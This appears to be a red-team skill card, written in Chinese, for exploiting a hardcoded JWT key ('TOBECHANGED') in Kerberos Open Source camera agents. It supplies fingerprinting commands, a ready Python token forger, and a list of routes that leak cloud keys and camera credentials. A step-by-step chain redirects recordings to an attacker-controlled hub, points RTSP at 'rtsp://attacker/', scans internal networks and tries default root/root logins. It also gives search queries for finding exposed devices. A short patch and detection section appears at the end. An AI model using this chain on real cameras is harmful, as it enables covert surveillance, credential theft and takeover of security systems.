---
name: kerberos-agent-jwt-default-key
aliases: ["摄像头密钥还是默认的", "伪造admintoken看视频", "这套摄像头签名没换过", "JWT密钥能猜出来"]
description: "Use when 目标是 Kerberos Open Source 摄像头 agent（<3.14.4）：硬编码 JWT key TOBECHANGED，伪造 admin token 读密钥、接管视频流。"
version: 1.0.0
revision_date: 2026-11-24
license: MIT
category: redteam
tags: [kerberos, kerberos-io, camera, iot, nvr, jwt, hs256, default-key, cve-2026-135208, onvif, rtsp, abraxas, 摄像头, 监控]
---

# Kerberos Agent < 3.14.4 — 硬编码 JWT key 伪造管理员（CVE-2026-135208）

CVSS 3.1 **9.8** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`，CWE-1394。2026-11-23 公开；VulnCheck / TheHackerWire / GHSA-3c52-7fc8-c39j 三处一致。目标形态：自建监控、门店 NVR、Kerberos Hub 边缘盒子。

## 一、指纹（30 秒定产品）

```bash
curl -s -m 5 http://T/health
# 返回 {"status":"ok"...} 风格 + Kerberos 的 communication 结构
curl -s -m 5 http://T/api/config -o /dev/null -w '%{http_code}\n'   # 401 = 有鉴权门，可能是修补版或配了 AGENT_JWT_SECRET
curl -s -m 5 http://T/ | head -c 300                                 # UI 标题 Kerberos Agent / Kerberos Open Source
```

默认监听 **80**（`AGENT_PORT` / `-port` 覆盖）。旧版 `/ws` 与 `/health` **完全免鉴权**（`/ws` 在 3.14.4 才加 token）。

## 二、根因（v3.14.1 原文）

`machinery/src/routers/http/jwt_middleware.go:21-24`：

```go
myKey := os.Getenv("AGENT_JWT_SECRET")
if myKey == "" {
    myKey = "TOBECHANGED"
}
m := jwt.GinJWTMiddleware{Realm: "kerberosio", Key: []byte(myKey), Timeout: 24*time.Hour, ...}
```

没设 `AGENT_JWT_SECRET` 的部署（默认 compose、老镜像、K8s 清单都是这个状态）签名密钥就是字面量 `TOBECHANGED`。同一文件 `Authenticator` 的账号口令也有默认值：`AGENT_USERNAME` 缺省 `root`、`AGENT_PASSWORD` 缺省 `root` → **root/root 直接登**。

## 三、伪造 token（HS256 手搓，不需要 pyjwt）

```python
import hmac, hashlib, base64, json, time
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b'=')
def forge(secret=b'TOBECHANGED', user='admin', role='admin'):
    h = b64(json.dumps({"alg":"HS256","typ":"JWT"}, separators=(',',':')).encode())
    p = b64(json.dumps({"id":{"username":user,"role":role},
                        "exp":int(time.time())+86400,
                        "orig_iat":int(time.time())}, separators=(',',':')).encode())
    sig = b64(hmac.new(secret, h+b'.'+p, hashlib.sha256).digest())
    return (h+b'.'+p+b'.'+sig).decode()
print(forge())
```

关键点：`IdentityHandler` 里是 `claims["id"].(map[string]interface{})` —— **`id` 必须是对象**（`{"username":"admin","role":"admin"}`），写成字符串会 panic/401；`Authorizator` 只判 `*models.User` 类型，不看 role 值。必须带 `exp`，gin-jwt 校验过期。

四种投递方式都收（`TokenLookup` 原文）：

```
header: Authorization      →  Authorization: Bearer <tok>
header: X-Authorization    →  X-Authorization: Bearer <tok>   # K8s apiserver service-proxy 场景
query:  token              →  /api/config?token=<tok>
cookie: jwt                →  Cookie: jwt=<tok>
```

## 四、拿到 token 后的面（v3.14.1 routes.go 全量）

| 路由 | 方法 | 价值 |
|---|---|---|
| `/api/config` | GET | **全量配置**：`hub_key`、`hub_private_key`、`encryption.symmetric_key`/`private_key`、`s3.secret_access_key`/`s3.access_key`、`mqtt_password`、`dropbox.access_token`、`capture.ipcamera.rtsp`（常带 `rtsp://user:pass@`）、`onvif_username/password`，外加一帧 `snapshot` base64 |
| `/api/config`（legacy `/config` 同） | POST | 整份 Config 重写并返回 `☄ Reconfiguring`（触发重载）：改 `hub_uri` 把事件/录像引到自己的 Hub，改 `capture.ipcamera.rtsp` 让 ffmpeg 去拉任意 URL，关 `capture.recording` |
| `/api/camera/discover?subnet=10.0.0.0/24` | GET | **内网扫段**（ONVIF WS-Discovery + TCP 端口扫 + MAC/vendor），摄像机、NVR、同网段设备清单 |
| `/api/camera/onvif/login` | POST | 自填 `onvif_xaddr` → 服务端去连任意地址（SSRF 探测 + 用给定凭据打内网 ONVIF） |
| `/api/camera/onvif/{capabilities,presets,gotopreset,pantilt,zoom,focus,inputs,outputs}` | POST | 云台控制 / 继电器动作 |
| `/api/camera/snapshot/jpeg`、`/base64` | GET | 实时画面抓帧 |
| `/api/camera/{restart,stop,record}` | POST | 停录 / 重启 / 强制录像 |
| `/api/dashboard`、`/api/days`、`/api/latest-events` | GET | 录像目录、运动事件、存储布局 |
| `/ws`（<3.14.4） | GET | **免鉴权实时视频流**，不需要任何 token |
| `/api/hub/verify`、`/api/persistence/verify` | POST | 让 agent 去连指定 Hub / 持久化端点（外向探测） |

## 五、典型链

1. `POST /api/login {"username":"root","password":"root"}` → 若未改默认口令，直接拿合法 token（不用伪造）。
2. 否则伪造 `TOBECHANGED` token → `GET /api/config` 收密钥与 RTSP/ONVIF 凭据。
3. `GET /api/camera/discover?subnet=<内网段>` 摸同网段；`POST /api/camera/onvif/login` 拿目标摄像机 device/capabilities。
4. `GET /ws`（旧版）或 `/api/camera/snapshot/jpeg` 落画面证据。
5. `GET /api/config` → 改 `hub_uri`/`hub_key` → `POST /api/config` → agent 重启后把事件、录像、缩略图推到攻击者 Hub（持续外带，不碰摄像头本身）。
6. 改 `capture.ipcamera.rtsp` 为 `rtsp://attacker/...` 或内网地址 → ffmpeg 侧 SSRF/协议探测，顺带让监控失效。

## 六、判据

- **L1（确认默认 key）**：伪造 token 打 `/api/dashboard` 或 `/api/config`，200 且返回 `config`/`snapshot` → 命中。
- **L2（确认 admin 语义）**：`GET /api/config` 里出现 `hub_key` 或 `encryption` 字段非空 → 已越过鉴权门读到密钥面。
- **L3（完整接管）**：`POST /api/config` 返回 `"☄ Reconfiguring"`，10-30 秒后 `GET /api/config` 里 `hub_uri` 变成自己写的值。

401/403 且 `/health` 200 → 目标已升 3.14.4 或设了 `AGENT_JWT_SECRET`：换 root/root 弱口令试一次，再放弃这条，转 `/ws` 旧版或 ONVIF 面。

## 七、坑

- 伪造 token 里 `id` 不是对象时 `IdentityHandler` 里 `claims["id"].(map[string]interface{})` 直接 panic → 服务端 500，看起来像"打不动"，其实是格式错。
- 有的镜像把 `AGENT_JWT_SECRET` 设成空字符串而不是不设 → 仍走 fallback；有的 compose 里写 `AGENT_JWT_SECRET: ""` 同样中招。
- 部分版本 `POST /api/config` 是**整份覆盖**：先 GET 原配置，`jq` 改字段再 POST，别只发增量 JSON，否则其余字段被清空、agent 起不来（等于把目标打瘫）。
- `/ws` 在 3.14.4 后要 `?token=`；旧版浏览器 UI 直接连，抓包能看到无 token 的 Upgrade。
- 默认口令登录没有锁定计数，别浪费字典；先 root/root、admin/admin 两发。

## 八、修与检测

- 修在 **3.14.4**（PR #361）：`jwt_secret.go` 首次启动生成 64 位 hex 写入 `data/config/jwt_secret`（0600），拒绝 `TOBECHANGED`；设了 `AGENT_JWT_SECRET` 则优先用 env；旧 key 在用会打 `event: jwt_secret_insecure` 日志。`/ws` 同版加鉴权。
- 检测：进程环境无 `AGENT_JWT_SECRET`、`data/config/jwt_secret` 不存在且版本 < 3.14.4 → 必中。日志里 `jwt_secret_insecure`、异常 `/api/config` 200 且 UA 非浏览器、`/ws` 无 token 的 Upgrade 都是信号。
- 资产侧：Kerberos Hub 用户、树莓派监控、门店 NVR 常见 80/8080 暴露；FOFA `body="Kerberos" && body="agent"`、`title="Kerberos"` 起手，再核 `/health`。

## 九、相关卡

`jwt-attacks`（HS256 弱密钥通用）、`jwt-bypass-pentest`（alg 混淆/kid 注入）、`gpu-panel-pentest` 不相关但同为设备面板；设备面继续走 `enterprise-vpn-attack` 的 IoT 段。
